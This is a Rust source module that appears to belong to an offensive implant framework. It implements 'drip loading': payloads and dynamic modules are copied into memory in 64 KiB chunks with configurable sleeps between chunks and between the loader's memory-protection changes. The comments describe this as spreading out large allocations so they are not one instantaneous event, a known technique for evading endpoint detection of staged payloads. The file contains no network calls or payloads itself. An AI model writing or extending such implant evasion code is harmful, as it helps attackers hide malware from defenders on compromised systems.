//! Drip Loading: chunked memory/file writes with short inter-chunk pauses so
//! large allocations/copies are not performed as one instantaneous event.
//! Disabled by default (`drip_delay_ms = 0`); configured from the embedded
//! implant config and bounded by the build/CLI/Web validation.

use std::sync::atomic::{AtomicU32, Ordering};
use std::time::Duration;

/// Chunk size shared by dynamic module memory copies and Ghost Stage-1 file
/// staging. 64 KiB keeps page-granular regions small without exploding delay
/// counts for multi-megabyte payloads.
pub const DEFAULT_CHUNK_BYTES: usize = 64 * 1024;
pub const MAX_DELAY_MS: u32 = 1000;

static DELAY_MS: AtomicU32 = AtomicU32::new(0);

pub fn configure(delay_ms: u32) {
    DELAY_MS.store(delay_ms.min(MAX_DELAY_MS), Ordering::SeqCst);
}

pub fn configured_delay_ms() -> u32 {
    DELAY_MS.load(Ordering::SeqCst)
}

/// Copies `src` into `dst` in `chunk_bytes` slices, sleeping `delay_ms`
/// between chunks when enabled. Returns the number of chunks copied (0 for an
/// empty buffer; a clean single copy when delay is zero).
pub fn copy_with_drip(
    dst: &mut [u8],
    src: &[u8],
    delay_ms: u32,
    chunk_bytes: usize,
) -> Result<usize, String> {
    if dst.len() != src.len() {
        return Err(format!(
            "drip copy length mismatch: {} != {}",
            dst.len(),
            src.len()
        ));
    }
    if src.is_empty() {
        return Ok(0);
    }
    if chunk_bytes == 0 {
        return Err("drip chunk bytes must be > 0".into());
    }
    if delay_ms == 0 {
        dst.copy_from_slice(src);
        return Ok(1);
    }
    let delay_ms = delay_ms.min(MAX_DELAY_MS);
    let mut off = 0usize;
    let mut chunks = 0usize;
    while off < src.len() {
        let end = (off + chunk_bytes).min(src.len());
        dst[off..end].copy_from_slice(&src[off..end]);
        chunks += 1;
        off = end;
        if off < src.len() {
            std::thread::sleep(Duration::from_millis(delay_ms as u64));
        }
    }
    Ok(chunks)
}

pub fn copy_with_global_drip(dst: &mut [u8], src: &[u8]) -> Result<usize, String> {
    copy_with_drip(dst, src, configured_delay_ms(), DEFAULT_CHUNK_BYTES)
}

/// Optional pause between dependent loader operations (e.g. per-page
/// protection transitions). No-op when drip delay is disabled.
pub fn maybe_pause() {
    let delay = configured_delay_ms();
    if delay > 0 {
        std::thread::sleep(Duration::from_millis(delay as u64));
    }
}
